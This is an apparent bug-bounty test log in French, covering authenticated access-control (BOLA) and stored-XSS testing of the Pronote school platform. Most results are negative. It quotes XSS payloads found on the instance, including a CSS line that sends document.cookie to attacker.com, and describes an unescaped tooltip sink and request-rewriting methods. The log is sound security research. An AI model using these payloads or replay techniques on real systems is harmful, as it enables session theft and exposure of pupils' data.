# Tests authentifiés — journal du 27/10/2026 (set 07)

Comptes du programme « HTL — Set 07 / 20 », utilisés en lecture seule, sans modification
d'identifiant, de mot de passe ni de code PIN. Aucune donnée d'élève n'a été exportée : les extraits
ci-dessous sont des identifiants techniques et des libellés de test.

## 1. Comptes : ce qui fonctionne, ce qui ne fonctionne pas

| Compte | Espace | 0000112p | 0000114p |
|---|---|---|---|
| FRAISSE (élève) | Élèves | **Connexion OK** (PIN 0000) | non testé |
| KDIAKITE (responsable) | Parents | **Connexion OK** (PIN 1111) | non testé |
| ABOUVIER (AESH) | Professeurs | **refusé** — « identifiant ou mot de passe incorrect » | **refusé** |
| JBENSOUSSAN (AED) | Professeurs | **refusé** | **refusé** |

Le mot de passe a été vérifié caractère par caractère dans le champ avant soumission
(longueur 14, valeur strictement identique à celle du set). Les comptes **AESH et AED ne
s'authentifient donc sur aucune des deux instances**, alors que le programme les annonce sur
`0000112p` : à signaler à l'organisateur, car cela bloque toute la partie « accès aux individus »
(AED = vue sur tous les individus, AESH = rattaché à un élève) — précisément le terrain des
vulnérabilités de contrôle d'accès.

> **Correction du 27/10 (après-midi) — voir §3 bis.** Ce n'était pas le bon espace de connexion :
> l'AESH se connecte par `accompagnant.html` et **fonctionne** ; l'AED relève de `viescolaire.html`
> et reste refusé. Le tableau ci-dessus garde la trace de la première tentative (espace
> « Professeurs »), qui n'était pas la bonne porte d'entrée.

Point d'attention : le PIN était demandé à la connexion et l'enregistrement de l'appareil est
**obligatoire** pour terminer l'authentification (annuler le dialogue ramène au formulaire). Deux
appareils de confiance nominatifs ont donc été créés, pour les comptes de test uniquement :
« Audit HTL 112P » (FRAISSE) et « Audit HTL parent » (KDIAKITE). C'est le flux normal de connexion,
mais c'est un état persistant à mentionner.

## 2. Format réel des requêtes authentifiées

```json
{
  "Signature": { "membre": { "N": "46#DmYZr8-Oezpk4OZngiDBe3yhtl5sD8FoANukCz7oG40", "G": 4 },
                 "onglet": 89 },
  "data": { "domaine": { "_T": 8, "V": "[4..62]" } }
}
```

- Dans l'**espace Élèves**, la signature ne porte que `onglet` : l'élève est implicitement le membre.
- Dans l'**espace Parents**, elle porte en plus `membre: { N: "<id>#<signature>", G: 4 }` — la
  référence de l'enfant (ici DIAKITE Adama, 4A, tandis que les deux comptes élèves du set sont
  FRAISSE et GALLOIS, eux aussi en 4A).

Le format `<id>#<signature>` est celui de tous les objets (messages, périodes, questions) :
`108#v-3etueyYTxN-7KAw6JaHWM9JAre_xy6php9fOd3Lew`. La signature ressemble à un HMAC calculé côté
serveur, donc non forgeable côté client.

### Test d'accès entre profils à exécuter (BOLA)

C'est le test décisif du programme :

1. relever la référence `membre` **légitime** d'un élève (par exemple celle de FRAISSE depuis sa
   propre session, ou celle du parent pour son enfant) ;
2. la rejouer dans une **autre** session (parent d'un autre enfant, AESH rattaché à un autre élève)
   sur une fonction qui rend des données personnelles (`DernieresNotes`, `ListeMessages`,
   `PageCahierDeTexte`) ;
3. conclure : si le serveur renvoie les données de l'élève visé, le contrôle de propriété est absent
   côté serveur (rupture de contrôle d'accès horizontale).

**Statut : non abouti.** L'appel direct de la couche `GApplication.communication.appelFonctionAsynchroneXML`
avec une référence modifiée n'a renvoyé aucune réponse exploitable (le rappel `callbackEvenement`
n'est pas rappelé pour un appel injecté hors du cycle de l'application). Deux voies restent à
essayer : passer par le client d'interception (Burp/Caido) avec le navigateur configuré, ou trouver
une fonction dont l'identifiant d'objet est un paramètre d'URL plutôt que du corps chiffré.

## 3. Injection HTML dans un QCM — ce qui a été observé et ce qui a été écarté

Une ressource pédagogique « poc (1 question) » (ARTS PLASTIQUES, déposée le 27 octobre) contient
dans son énoncé, tel que renvoyé par le serveur :

```json
"enonce": "<div data-tooltip=\"default\" data-tooltip-html=\"<img src=/_ onerror=alert(document.domain)>\" style=\"cursor:help\">Survoler pour tester</div>"
```

Il s'agit du test d'un autre chercheur. Chaîne de rendu analysée :

| Maillon | Résultat |
|---|---|
| `UtilitaireQCM.composeEnonce(aQuestion)` | renvoie **tel quel** `aQuestion.enonce` (aucun assainissement) |
| `IE.jsx.str("div", {class:['enonce', …]}, lEnonce)` | renvoie une chaîne **échappée** (`&lt;b&gt;` pour `<b>`) — vérifié en direct dans la page |
| `Tooltip` (`data-tooltip-html`) | `lJText.get(0).innerHTML = lLabel` **sans échappement** (`lAvecTraitementEnTexte = false`) |

Conclusion honnête : le composant d'info-bulle est bien un **puits non échappé** (tout élément
portant `data-tooltip-html` injecte du HTML dans le DOM), mais l'énoncé d'un QCM passe par un chemin
qui **échappe** — le payload ci-dessus ne s'exécute donc pas par cette voie. Pour transformer ce
constat en vulnérabilité, il faut trouver un champ rendu par un chemin non échappé (piste : les
champs `libelleHtml` / `feedback` des réponses de QCM, ou le module de messagerie qui remplit le fil
avec `ieHtml(...)`).

## 3 bis. Comptes AED/AESH : la cause du refus (27/10, après-midi)

Le refus des comptes AED et AESH venait du **mauvais espace de connexion**. Les espaces proposés sur
`0000112p` sont : `professeur.html`, `viescolaire.html`, `parent.html`, `accompagnant.html`,
`eleve.html`. Un **AED** se connecte à l'espace **Vie scolaire**, un **AESH** à l'espace
**Accompagnants** — pas à « Professeurs ».

| Compte | Espace tenté | Résultat |
|---|---|---|
| JBENSOUSSAN (AED) | Professeurs | refusé |
| JBENSOUSSAN (AED) | **Vie scolaire** | **encore refusé** (mot de passe revérifié : 11 et 14 caractères exacts) |
| ABOUVIER (AESH) | Professeurs | refusé |
| ABOUVIER (AESH) | **Accompagnants** | **connexion OK** (PIN 7777) |

L'AESH est rattaché à un seul élève : **BLONDEAU Victoire (3D)**. Son appareil a été enregistré sous
« Audit HTL AESH ». Le compte AED reste inopérant sur les deux espaces : à signaler à l'organisateur.

Droits effectivement chargés pour le compte AESH (extrait de `GApplication.droits`) :

| Droit | Valeur |
|---|---|
| `VoirTousLesEleves` | **false** |
| `consulterDonneesAdministrativesAutresEleves` | **true** |
| `ConsulterIdentiteEleve` | true |
| `ConsulterPhotosEleves` | true |
| `ConsulterFichesResponsables` | true |
| `AvecDiscussion` / `AvecDiscussionPersonnels` | true |
| `AutoriserCommunicationsToutesClasses` | false |

## 3 ter. Protocole réel des requêtes authentifiées

Deux formes cohabitent, selon l'espace :

**Espace Élèves** — l'identité est portée par la session, la signature ne contient pas de membre :

```json
POST /pronote/appelfonction/3/1029021/6239c870…
{"session":1029021,"no":"6239c870…","id":"Navigation",
 "dataSec":{"Signature":{"onglet":89},"data":{"onglet":89,"ongletPrec":131}}}
```

**Espaces Parents / Accompagnants** — la référence de l'élève est transmise à chaque appel :

```json
POST /pronote/appelfonction/25/8045017/da16b61e…
{"session":8045017,"no":"da16b61e…","id":"DernieresNotes",
 "dataSec":{"Signature":{"membre":{"N":"46#Oga32gCrrB4KK9I2mcILLCj5LVxdQmbb2N40r01kCt0","G":4},"onglet":198},
 "data":{"Periode":{"N":"105#XZsDh8QnjRvGgZ11WCTZRmaohRuq8ESJonc23KqpmRM","G":2,"L":"Trimestre 1"}}}}
```

Le `no` est le numéro d'ordre de la session chiffré par `getChaineChiffreeAES()` (clé négociée à
la connexion). Les références d'objets suivent le format `<id>#<signature opaque>`.

## 3 quater. Test d'accès horizontal (BOLA) — **résultat négatif, contrôle effectif**

> **Réserve du 27/10 (soirée).** Les tests de cette section mélangent deux méthodes : la réécriture
> en vol (fiable) et l'injection directe (non fiable — voir [07-correction-methodologie.md](07-correction-methodologie.md)).
> Le résultat négatif a été **reproduit et confirmé par la méthode fiable** le 27/10 au soir : le
> paramètre `membre` est ignoré, l'identité vient de la session. Les conclusions de cette section
> restent donc valides, mais un test attribué à la mauvaise méthode ne doit pas être cité comme preuve.

Méthode : instrumentation de la page (réécriture du corps au moment de l'envoi, `JSON.stringify`
filtré sur `dataSec.Signature.membre`), ce qui laisse l'application générer un `no` valide tout en
substituant la référence. Trois rejeux de `DernieresNotes`, du plus faible au plus fort :

| # | Session | Référence `membre` envoyée | Réponse du serveur |
|---|---|---|---|
| 1 | AESH (BLONDEAU) | `46#Oga32…kCt0` (légitime) | 200, données de l'élève |
| 2 | AESH (BLONDEAU) | `46#Oga32…kCt1` (signature altérée d'un caractère) | 200, données de l'élève de la session |
| 3 | AESH (BLONDEAU) | `46#gvxwgk…LZvE` (**élève du responsable, non rattaché**) | `{"Erreur":{"G":20,"Titre":"La page a expiré ! (11)"}}` **+ session détruite** (« Vous avez été déconnecté ») |

Interprétation :

- Le serveur **ne vérifie pas la signature** fournie : une signature altérée repasse par le membre
  par défaut de la session (comportement *fail-safe*, pas d'escalade).
- Le serveur **vérifie l'appartenance du membre à la session** : une référence valide d'un autre
  élève est rejetée et **invalide la session** (comportement *fail-closed*).

**Conclusion : pas de rupture de contrôle d'accès horizontal sur ce vecteur.** C'est un point solide
du produit, à ne pas re-tester. Le vecteur « liste d'élèves » et le droit
`consulterDonneesAdministrativesAutresEleves` restent à explorer.

### Trois tests complémentaires du même contrôle (27/10, fin de journée)

**(a) Espace Élèves — la référence `membre` est ignorée.** L'espace Élèves ne transmet jamais de
`membre` : l'identité vient de la session. Pour vérifier que le serveur ne se laisse pas influencer,
la référence a été **ajoutée** dans la requête `DernieresNotes` (élève FRAISSE) :

| Requête | `moyGenerale` | Référence du 1er service |
|---|---|---|
| Avec `membre` = autre élève (`46#Oga32…`) | 11,83 | `131#oVDiu-4f6sdHR4iGY94tzGppKg4F-eIn6nm4Vvp40zE` |
| Sans `membre` | 11,83 | `131#oVDiu-4f6sdHR4iGY94tzGppKg4F-eIn6nm4Vvp40zE` |

Réponses **identiques** : la référence fournie n'a aucun effet, le serveur s'en tient à la session.

**(b) Espace Parents — accès à une étiquette de messagerie d'un autre compte.** Les étiquettes
(« Brouillons », « Corbeille ») sont propres à chaque utilisateur, avec leurs propres signatures.
Appel `ListeMessagerie` depuis la session du responsable KDIAKITE en désignant l'étiquette
« Brouillons » de l'élève FRAISSE (`51#hfFmw4LDpt6Fz3AYrznzIcXvxPv1o7pjtXVBTfe9x3g`) :

```json
{"Erreur":{"G":3,"Titre":"Accès refusé","Message":""}}
```

Session détruite dans la foulée (« Vous avez été déconnecté »). C'est la forme **explicite** du même
contrôle, là où la référence de membre produisait un message de session expirée.

**(c) Authentification — le mot de passe ne circule pas.** Chaîne de connexion reconstituée :
`Identification` (identifiant + espace) → réponse contenant `challenge` (16 octets aléatoires) ;
`Authentification` → envoi d'un **challenge calculé** (48 octets), jamais du mot de passe. Le libellé
n'est renvoyé qu'après validation. Le jeton `no` reste à usage unique et séquentiel.

**Bilan de contrôle d'accès : trois vecteurs indépendants, trois refus.** `membre` hors périmètre →
session détruite ; référence d'objet d'autrui → `Accès refusé` ; `membre` injecté dans l'espace
Élèves → ignoré. C'est une conception défensive cohérente, à ne pas présenter comme un défaut.

## 3 quinquies. XSS stockée — **résultat négatif, échappement effectif**

L'instance `0000114p` contient plusieurs dizaines d'alertes de sécurité (incendie, confinement,
nucléaire) créées entre le 23 et le 27 octobre par d'autres participants, **remplies de charges
XSS** : `<script>alert(1);</script>`, `<svg onload=alert(1)>`, `<img src=x onerror=…>`,
`<div onmouseover=…>`, `<b style=…>`, `<h1>`, `</div><script>alert(1)</script><!--`, et même une
charge CSS `@import url('http://attacker.com/exfil?data=' + document.cookie)`. Un QCM de test
(« poc (1 question) ») contient la même démarche dans son énoncé, avec `data-tooltip-html`.

Analyse faite en direct sur la page authentifiée :

| Vérification | Résultat |
|---|---|
| Éléments `<script>` vivants contenant `alert(1)` | **0** |
| Éléments `<img src=x>` vivants (donc `onerror` armé) | **0** |
| Nature des charges dans le DOM | **nœuds texte** (`&lt;img src=x onerror=…&gt;`) |
| Fenêtre d'alerte, contenu HTML | échappé (`&lt;img …&gt;` dans un nœud texte) |

Chaîne du puits `Tooltip` analysée dans le bundle : `lJText.get(0).innerHTML = lLabel` **sans
échappement** dès que l'élément porte `data-tooltip-html` (`lAvecTraitementEnTexte = false`).
Recherche exhaustive de la chaîne `data-tooltip-html` dans **tous** les bundles chargés : **une seule
occurrence**, sa définition (`Tooltip.attrHtml`). Aucun composant n'alimente donc ce puits avec des
données utilisateur — le puits existe, mais il est sans source.

**Conclusion : pas de XSS stockée démontrable.** Les charges déposées par les autres participants
sont rendues en texte échappé, dans le tchat comme dans les alertes. L'énoncé de QCM suit un chemin
qui échappe également (`IE.jsx.str`).

## 3 sexies. Deux pistes non abouties (à documenter comme telles, pas comme vulnérabilités)

**Photos de profil (CVE-2025-69727).** La fonction `composeUrlImgPhotoIndividu(aIndividu)` du bundle
construit l'URL ainsi :

```js
composeUrlFichier('FichiersExternes', libelle.replace(/[\s]/gi, '_') + '.jpg', new ObjetElement('', numero))
// → /pronote/FichiersExternes/<paramètre chiffré AES>/<Nom>.jpg?Session=<numéro de session>
```

Le chiffrement se fait **côté client** (clé et IV négociés à la connexion), donc la construction
d'une URL pour un individu arbitraire est théoriquement possible depuis n'importe quelle session.
Test réalisé depuis la session de l'élève FRAISSE avec la référence de l'élève rattaché au compte
AESH (`{N: "46#Oga32…"}`) : **HTTP 404**. Le format exact attendu par le serveur n'a pas été trouvé.
La version cible (2026.2.7) est postérieure à la version corrigée annoncée (< 2025.2.8), ce qui rend
le défaut peu probable ici. Piste close faute de reproduction ; ne pas présenter comme un constat.

**Endpoints mobiles.** `mobile.eleve.html`, `mobile.parent.html`, `mobile.professeur.html`,
`mobile.viescolaire.html`, `mobile.accompagnant.html` répondent 200 sur les deux instances, mais ce
sont des coquilles HTML qui chargent leurs bundles — aucune donnée, aucun secret, et une CSP à
`nonce` présente dans le balisage. Rien d'exploitable en l'état sans authentification mobile dédiée.

## 3 septies. En-têtes des pages authentifiées (constat retenu)

Relevé sur les réponses servies **après authentification** :

| En-tête | `/pronote/eleve.html` | `/pronote/mobile.eleve.html` |
|---|---|---|
| `X-Frame-Options` | **absent** | **absent** |
| `Content-Security-Policy` | **absente** | **absente** |
| `Cache-Control` | `no-store, no-cache, must-revalidate` | idem |
| `Strict-Transport-Security` | présent | présent |
| `X-Content-Type-Options` | `nosniff` | `nosniff` |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | idem |

Le constat de clickjacking (01-clickjacking.md) s'étend donc à l'interface authentifiée : une page
tierce peut encadrer une session ouverte et superposer un calque sur une action métier. C'est
l'impact à mettre en avant dans le rapport R1, et non seulement le détournement du formulaire de
connexion.

## 3 octies. Contrôle d'accès vertical et surface réelle de l'application

> **Réserve du 27/10 (soirée) — section partiellement invalidée.** Les appels rejoués ci-dessous sont
> des **injections directes** (`appelFonctionAsynchroneXML` sans bloc `dataSec.Signature`) : ce chemin
> ne produit jamais d'appel valide — `PageAccueil`, que l'application utilise en permanence, y répond
> « Vos droits sont insuffisants » de la même façon. Les refus listés ici ne prouvent donc rien.
> Le contrôle vertical a depuis été **refait par la méthode fiable** : `ListeEleves` depuis l'élève
> avec enveloppe complète est refusé, et le refus invalide la session. Voir
> [07-correction-methodologie.md](07-correction-methodologie.md).

Le bundle expose l'énumération complète des onglets : `TypeGenreOngletInternet` contient **290
entrées** (noms + numéros), dont beaucoup ne sont pas destinées aux élèves —
`36 = Onglet_InfoMedicale`, `105 = Onglet_ListeEleves`, `66 = _Onglet_ListePersonnelEtablissement`,
`77 = Onglet_TrombinoscopeClasse`, `49 = Onglet_InfosPerso`, `64 = Onglet_ResultatClasses`.
C'est la carte exacte de la surface applicative, utile pour cibler les contrôles.

Appels rejoués depuis la session **élève** (FRAISSE), sur des onglets réservés au personnel :

| Fonction demandée | Réponse du serveur |
|---|---|
| `ListeEleves` | `{"Erreur":true,"MessageErreur":"Vos droits sont insuffisants pour effectuer cette opération."}` |
| `InfoMedicale` | `{"Erreur":{"G":8,"Titre":"La page a expiré ! (1)"}}` puis **session détruite** |

Les autres noms testés (`InfosPerso`, `Dossier`, `FicheScolaire`, `FicheBrevet`,
`ListePersonnelEtablissement`, `ResultatClasses`, `EquipePedagogique`, `AbsencesEtRetards`,
`Punitions`, `Dispenses`, `TrombinoscopeClasse`) n'ont produit **aucune requête** : ce ne sont pas des
noms de fonctions de l'API, mais des libellés d'onglets. La correspondance onglet → fonction n'est
pas exposée côté client, et deviner ne mène nulle part.

**Conclusion : le contrôle d'accès vertical est effectif**, avec deux formes de refus selon la
fonction (message de droits explicite, ou rejet de session). À noter au passage : le serveur
**invalide la session** dès qu'une tentative non autorisée est détectée, ce qui coupe court à toute
exploration par tâtonnement.

## 4. Ce qui reste à tester (par ordre de rendement)

> **Mise à jour du 27/10 (soirée).** Les points 1 et 5 ont été traités par une méthode fiable, et le
> point 2 a été re-testé : voir [10-verrouillage-authentification.md](10-verrouillage-authentification.md)
> (limitation des tentatives, rejeu du challenge) et
> [11-controle-acces-114p-aesh-fichiers.md](11-controle-acces-114p-aesh-fichiers.md) (périmètre des
> professeurs, droit AESH, en-têtes des fichiers). Les constats et contre-tests y sont consignés ;
> les lignes ci-dessous restent la liste d'origine, à lire avec cette mise à jour.

1. **BOLA / IDOR** — le test du point 2, dès qu'un moyen d'injecter une requête est en place.
2. **XSS côté messagerie** — vérifier si le corps d'un message est échappé : le module remplit le fil
   via `ieHtml(...)` (donc `innerHTML`). Un message contenant du HTML envoyé entre comptes de test
   trancherait immédiatement.
3. **AESH/AED** — dès que les comptes sont utilisables : accès à un élève non rattaché, écriture par
   un AED en lecture seule.
4. **Élévation de fonction** — depuis un compte élève, appeler une fonction réservée au personnel.
5. **Professeur (0000114p)** — SIMON (5A) et JOLYA : vérifier le périmètre de classes réellement
   accessible (hors de ses classes = rupture de contrôle d'accès vertical).

## 5. Règle de conduite observée

Aucune écriture, aucun envoi de message, aucune modification de ressource, aucun test de charge.
Les seules écritures faites sont celles imposées par le flux de connexion (enregistrement des deux
appareils de confiance). Toutes les captures sont limitées à un extrait, sans lecture de données
personnelles au-delà du nécessaire.
